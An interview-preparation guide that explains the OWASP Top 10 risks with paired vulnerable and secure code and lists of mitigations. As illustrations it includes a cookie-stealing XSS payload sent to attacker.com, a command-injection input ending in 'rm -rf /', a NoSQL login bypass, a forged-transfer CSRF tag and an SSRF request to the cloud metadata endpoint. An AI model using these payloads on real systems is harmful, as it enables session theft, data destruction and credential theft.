# OWASP Top Ten

The OWASP Top 10 is a standard awareness document for web application security. It represents a broad consensus about the most critical security risks to web applications and is a foundational topic in security engineering interviews.

---

### Q1. What is the OWASP Top 10 and how should organizations use it?

**Answer:**

The OWASP Top 10 is a periodically updated list of the ten most critical web application security risks, published by the Open Web Application Security Project (OWASP). It is based on data from application security companies, bug bounty programs, and community surveys. The current version (2021) reflects modern web application architectures and attack patterns.

Organizations should use the OWASP Top 10 as a baseline awareness tool and minimum security standard, not as an exhaustive security program. It serves several purposes: educating developers about common vulnerabilities, establishing minimum security testing requirements, informing secure coding standards, and providing a common vocabulary for discussing application security risks.

The 2021 OWASP Top 10 categories are:

1. A01: Broken Access Control
2. A02: Cryptographic Failures
3. A03: Injection
4. A04: Insecure Design
5. A05: Security Misconfiguration
6. A06: Vulnerable and Outdated Components
7. A07: Identification and Authentication Failures
8. A08: Software and Data Integrity Failures
9. A09: Security Logging and Monitoring Failures
10. A10: Server-Side Request Forgery (SSRF)

In interviews, demonstrate that you understand the Top 10 is a starting point. A mature application security program goes well beyond it, incorporating threat modeling, security architecture reviews, and continuous security testing tailored to the specific application's risk profile.

---

### Q2. Explain Broken Access Control (A01) and provide examples of common vulnerabilities.

**Answer:**

Broken Access Control occurs when the application does not properly enforce restrictions on what authenticated users are allowed to do. It moved to the number one position in the 2021 Top 10, reflecting its prevalence and severity.

Common vulnerability patterns:

**Insecure Direct Object Reference (IDOR):** The application uses user-supplied input to directly access objects without verifying authorization. For example, changing `/api/orders/1234` to `/api/orders/1235` to access another user's order.

**Missing function-level access control:** Administrative endpoints are not protected by authorization checks. The UI hides the admin link, but the endpoint `/api/admin/users` is accessible to any authenticated user.

**Parameter tampering:** The application trusts client-supplied data for authorization decisions. For example, a hidden form field `role=user` that an attacker changes to `role=admin`.

**Privilege escalation:** A regular user can perform administrative actions because the backend does not verify the user's role before executing the operation.

**CORS misconfiguration:** Overly permissive CORS settings allow unauthorized origins to make authenticated requests.

Mitigations:

- Implement authorization checks server-side for every request, not just in the UI
- Use a centralized authorization mechanism (middleware or policy engine) rather than ad-hoc checks in each handler
- Deny by default -- require explicit permission grants
- Implement comprehensive automated tests for access control, including negative tests (verify that User A cannot access User B's resources)
- Log access control failures and alert on patterns indicating probing

```python
# Vulnerable
@app.route('/api/orders/<order_id>')
def get_order(order_id):
    return db.orders.find_one({'id': order_id})

# Secure
@app.route('/api/orders/<order_id>')
@require_auth
def get_order(order_id):
    order = db.orders.find_one({'id': order_id})
    if order['user_id'] != current_user.id:
        abort(403)
    return order
```

---

### Q3. What are injection attacks and how do you prevent them?

**Answer:**

Injection attacks occur when untrusted data is sent to an interpreter as part of a command or query. The attacker's hostile data tricks the interpreter into executing unintended commands or accessing unauthorized data. While SQL injection is the most well-known, injection encompasses many variants.

**SQL Injection:** Attacker inserts SQL code into input fields that are concatenated into queries.

```python
# Vulnerable
query = f"SELECT * FROM users WHERE username = '{username}'"

# Secure - parameterized query
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))
```

**NoSQL Injection:** Similar concept applied to NoSQL databases. In MongoDB, an attacker might submit `{"$gt": ""}` as a password field to bypass authentication.

**OS Command Injection:** User input is passed to a system shell.

```python
# Vulnerable
os.system(f"ping {user_input}")
# Attacker input: "127.0.0.1; rm -rf /"

# Secure - use subprocess with argument list
subprocess.run(["ping", "-c", "4", user_input], shell=False)
```

**LDAP Injection:** User input is incorporated into LDAP queries without sanitization.

**Template Injection (SSTI):** User input is embedded in server-side templates, allowing code execution.

Prevention strategies (defense in depth):

1. **Parameterized queries/prepared statements:** The primary defense against SQL injection. The query structure is defined separately from the data.
2. **Input validation:** Validate type, length, format, and range. Use allowlists where possible.
3. **Output encoding:** Encode data appropriately for the context (HTML, URL, JavaScript, SQL).
4. **ORMs:** Object-relational mappers typically generate parameterized queries, though they can still be misused.
5. **Least privilege database accounts:** Even if injection succeeds, the damage is limited by the account's permissions.
6. **WAF rules:** Web application firewalls can detect common injection patterns as an additional layer.

---

### Q4. Explain Cross-Site Scripting (XSS) and its three main types.

**Answer:**

Cross-Site Scripting (XSS) occurs when an application includes untrusted data in a web page without proper validation or encoding, allowing an attacker to execute scripts in the victim's browser. XSS can lead to session hijacking, credential theft, defacement, and malware distribution.

**Reflected XSS:** The malicious script is part of the victim's request and is reflected back in the response. For example, a search query parameter `?q=<script>document.location='https://attacker.com/steal?c='+document.cookie</script>` that is rendered unencoded in the search results page. The attacker must trick the victim into clicking a crafted link.

**Stored XSS:** The malicious script is permanently stored on the target server (in a database, message forum, comment field, etc.) and served to users who view the affected page. This is more dangerous than reflected XSS because it does not require the victim to click a crafted link -- simply viewing the page triggers the attack.

**DOM-based XSS:** The vulnerability exists in client-side JavaScript that processes data from an untrusted source (URL fragment, `window.name`, `postMessage`) and writes it to the DOM without sanitization. The malicious payload never reaches the server.

```javascript
// Vulnerable DOM-based XSS
document.getElementById('output').innerHTML = location.hash.substring(1);

// Secure
document.getElementById('output').textContent = location.hash.substring(1);
```

Prevention:

- **Output encoding:** Encode data for the appropriate context (HTML entity encoding, JavaScript encoding, URL encoding, CSS encoding). Use framework auto-encoding (React's JSX auto-escapes by default).
- **Content Security Policy (CSP):** A strong CSP prevents inline script execution and restricts script sources, mitigating the impact of XSS even if a vulnerability exists.
- **HTTP-only cookies:** Prevent JavaScript from accessing session cookies, limiting the impact of XSS.
- **Input validation:** Reject or sanitize input that contains unexpected characters.
- **Trusted Types API:** A browser API that enforces type-safe DOM manipulation, preventing DOM-based XSS.

---

### Q5. What is CSRF and how do modern frameworks prevent it?

**Answer:**

Cross-Site Request Forgery (CSRF) is an attack where a malicious website causes a user's browser to perform an unwanted action on a trusted site where the user is authenticated. The attack exploits the fact that browsers automatically include cookies (including session cookies) with requests to a domain, regardless of the origin of the request.

Example: a user is logged into their bank. They visit a malicious site that contains:

```html
<img src="https://bank.com/transfer?to=attacker&amount=10000" />
```

The browser sends the request to bank.com with the user's session cookie, and if the bank does not have CSRF protection, the transfer executes.

Modern frameworks prevent CSRF through several mechanisms:

**Synchronizer Token Pattern:** The server generates a random token and includes it in forms as a hidden field. The server validates the token on form submission. Since the attacker's site cannot read the token (due to same-origin policy), they cannot include it in the forged request. Django, Rails, and Spring Security implement this by default.

**SameSite Cookie Attribute:** Setting `SameSite=Strict` or `SameSite=Lax` on cookies prevents them from being sent with cross-origin requests. `SameSite=Lax` (the default in modern browsers) allows cookies on top-level navigations but blocks them on cross-origin POST requests, preventing most CSRF attacks.

**Double Submit Cookie:** The server sets a random value in both a cookie and a request header/parameter. The server verifies they match. Since an attacker can cause the browser to send the cookie but cannot read it (due to same-origin policy) or set the header, they cannot perform the attack.

**Custom Request Headers:** For AJAX requests, requiring a custom header (e.g., `X-Requested-With`) leverages the fact that cross-origin requests with custom headers trigger a CORS preflight that the attacker's site cannot satisfy.

For modern SPAs using token-based authentication (JWT in Authorization header rather than cookies), CSRF is largely mitigated because the browser does not automatically include the Authorization header in cross-origin requests.

---

### Q6. Explain Server-Side Request Forgery (SSRF) and why it became a Top 10 entry.

**Answer:**

Server-Side Request Forgery (SSRF) occurs when an attacker can cause a server-side application to make HTTP requests to an arbitrary URL chosen by the attacker. The server acts as a proxy, allowing the attacker to access internal resources, cloud metadata services, and other systems that are not directly accessible from the internet.

SSRF became a Top 10 entry (A10 in 2021) because modern cloud architectures greatly amplify its impact. In cloud environments, SSRF can access the instance metadata service (e.g., `http://169.254.169.254/latest/meta-data/`) to retrieve IAM credentials, which can then be used to access other cloud resources. The 2019 Capital One breach, which exposed over 100 million records, involved SSRF exploitation of the AWS metadata service.

Common SSRF scenarios:

```python
# Vulnerable - user controls the URL
@app.route('/fetch')
def fetch_url():
    url = request.args.get('url')
    response = requests.get(url)  # Attacker sets url=http://169.254.169.254/...
    return response.text
```

- URL preview features (fetching content from a user-supplied URL)
- Webhook configurations (the application makes callbacks to user-specified URLs)
- PDF generators that render HTML from external sources
- File import from URL functionality

Mitigations:

1. **Allowlist validation:** Only allow requests to known, trusted domains. Deny by default.
2. **Block internal IP ranges:** Filter out requests to private IP ranges (10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16), loopback (127.0.0.0/8), link-local (169.254.0.0/16), and metadata endpoints.
3. **IMDSv2:** On AWS, require IMDSv2 (token-based) for metadata service access, which mitigates simple SSRF attacks against the metadata endpoint.
4. **Network segmentation:** Place the application in a network segment that cannot reach sensitive internal services.
5. **DNS resolution validation:** Resolve the hostname and validate the IP address before making the request, to prevent DNS rebinding attacks.
6. **Disable HTTP redirects:** Prevent attackers from using redirects to bypass URL validation.

---

### Q7. What is Security Misconfiguration (A05) and what are the most common examples?

**Answer:**

Security Misconfiguration occurs when security settings are not defined, implemented, or maintained properly. It is consistently one of the most prevalent categories because it applies to every level of the technology stack -- from operating systems and web servers to application frameworks and cloud services.

Common examples:

**Default credentials:** Leaving default usernames and passwords on databases, admin panels, routers, and IoT devices. Default credentials are publicly documented and are the first thing attackers try.

**Unnecessary features enabled:** Debug endpoints, sample applications, directory listings, verbose error messages, and unnecessary HTTP methods (TRACE, OPTIONS) exposed in production.

**Missing security headers:** Absence of headers like `Strict-Transport-Security`, `Content-Security-Policy`, `X-Content-Type-Options`, `X-Frame-Options`, and `Referrer-Policy`.

```
# Recommended security headers
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
Content-Security-Policy: default-src 'self'; script-src 'self'
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=()
```

**Cloud misconfigurations:** Public S3 buckets, overly permissive security groups, unused IAM roles with excessive permissions, unencrypted storage, disabled logging.

**Outdated software:** Running software versions with known vulnerabilities because patch management is not in place.

**Permissive CORS:** Setting `Access-Control-Allow-Origin: *` on APIs that handle sensitive data.

Prevention:

- Implement a hardening baseline for each technology in the stack
- Use infrastructure as code to ensure consistent, reviewable configurations
- Run automated configuration scanning tools (ScoutSuite, Prowler for AWS; CIS Benchmark tools)
- Implement a minimal installation principle -- remove or disable all unnecessary features
- Conduct regular configuration audits
- Use environment-specific configurations (never deploy with development settings)

---

### Q8. How does the Vulnerable and Outdated Components (A06) risk manifest and how do you manage it?

**Answer:**

This risk arises when applications use libraries, frameworks, or other software components with known vulnerabilities. Modern applications depend on hundreds of third-party packages, and any one of them can introduce vulnerabilities.

The risk manifests in several ways:

- A direct dependency has a published CVE (e.g., Log4Shell in Apache Log4j)
- A transitive dependency (dependency of a dependency) has a vulnerability
- An end-of-life library no longer receives security patches
- Developers pin old versions and never update

The impact can be severe. Log4Shell (CVE-2021-44228) affected virtually every Java application using Log4j 2.x and allowed remote code execution. The Equifax breach (2017) exploited a known vulnerability in Apache Struts that had a patch available for months.

Management strategies:

**Software Composition Analysis (SCA):** Tools like Snyk, Dependabot, Trivy, and OWASP Dependency-Check scan dependencies for known vulnerabilities and generate alerts.

**Automated dependency updates:** Services like Dependabot and Renovate automatically create pull requests when dependencies have updates, including security patches.

**Software Bill of Materials (SBOM):** Generate and maintain an SBOM (in CycloneDX or SPDX format) to inventory all components. This enables rapid impact assessment when new vulnerabilities are disclosed.

```bash
# Generate SBOM with Syft
syft packages dir:. -o cyclonedx-json > sbom.json

# Scan for vulnerabilities with Grype
grype sbom:sbom.json
```

**Dependency policies:** Define policies for acceptable license types, maximum vulnerability severity before blocking deployment, and maximum age of dependencies. Enforce these in CI/CD pipelines.

**Minimal dependencies:** Evaluate whether each dependency is necessary. A utility library that provides one function you use may not be worth the ongoing maintenance burden.

---

### Q9. What are Software and Data Integrity Failures (A08)?

**Answer:**

Software and Data Integrity Failures relate to code and infrastructure that do not protect against integrity violations. This category, introduced in the 2021 Top 10, covers scenarios where applications rely on plugins, libraries, or modules from untrusted sources, repositories, or CDNs without verifying integrity.

Key attack vectors:

**Supply chain attacks:** An attacker compromises a popular package in a public registry (npm, PyPI) and injects malicious code. When developers install or update the package, the malicious code executes in their environment. The SolarWinds attack (2020) is the most notable supply chain compromise, where attackers injected malicious code into the SolarWinds Orion build pipeline.

**CI/CD pipeline compromise:** An attacker gains access to the CI/CD system and modifies the build process to inject backdoors into the compiled application. Without integrity verification (code signing, reproducible builds), the compromise is undetectable.

**Insecure deserialization:** The application deserializes untrusted data without validation, allowing attackers to manipulate serialized objects to achieve remote code execution, replay attacks, or privilege escalation.

```java
// Vulnerable - deserializing untrusted input
ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
Object obj = ois.readObject(); // Attacker controls the serialized object

// Secure - use allowlists or alternative formats
// Use JSON with explicit type mapping instead of Java serialization
```

**Auto-update without verification:** Applications that download and apply updates without verifying digital signatures can be tricked into installing malicious updates.

Mitigations:

- Verify digital signatures on all software and updates
- Use lock files (`package-lock.json`, `Pipfile.lock`) to pin exact dependency versions
- Implement Subresource Integrity (SRI) for CDN-hosted scripts
- Sign CI/CD artifacts and verify signatures before deployment
- Use private package registries that proxy and scan public packages
- Avoid native serialization formats; use JSON or Protocol Buffers with explicit type handling

---

### Q10. How should Security Logging and Monitoring Failures (A09) be addressed in a modern application?

**Answer:**

Security Logging and Monitoring Failures occur when the application does not generate sufficient security-relevant logs, does not monitor those logs for suspicious activity, or does not respond to detected incidents in a timely manner. Without effective logging and monitoring, breaches go undetected -- the average time to identify a breach is measured in months, not hours.

What to log:

- Authentication events: successful and failed logins, MFA challenges, password changes
- Authorization failures: access denied events, especially patterns of access probing
- Input validation failures: blocked requests, WAF triggers
- Application errors: unhandled exceptions, especially those that might indicate exploitation attempts
- Administrative actions: configuration changes, user management, permission modifications
- Data access: read/write operations on sensitive data (especially for compliance)

What NOT to log:

- Passwords or credentials (even in failed login attempts)
- Full credit card numbers or SSNs
- Session tokens or API keys
- Personal data beyond what is necessary for the log's purpose

Logging architecture:

```yaml
# Application -> Log shipper -> Centralized log store -> SIEM -> Alerts
application:
  log_format: structured_json
  log_level: info
  sensitive_field_masking: enabled

shipping:
  agent: fluentbit
  destination: elasticsearch

monitoring:
  siem: elastic_security
  alert_channels: [pagerduty, slack]

retention:
  security_logs: 1_year
  access_logs: 90_days
  audit_logs: 7_years
```

Detection rules to implement:

- Multiple failed login attempts from the same IP (brute force)
- Successful login from a new geographic location (credential compromise)
- Spike in authorization failures for a single user (access probing)
- Large data export or download (data exfiltration)
- Administrative action outside business hours

In interviews, emphasize that logging and monitoring are only valuable if they lead to action. An alert that is never investigated is worse than no alert because it creates a false sense of security.

See also: [SIEM and Log Analysis](../05_security_operations/siem_and_log_analysis.md) for detailed SIEM implementation guidance.
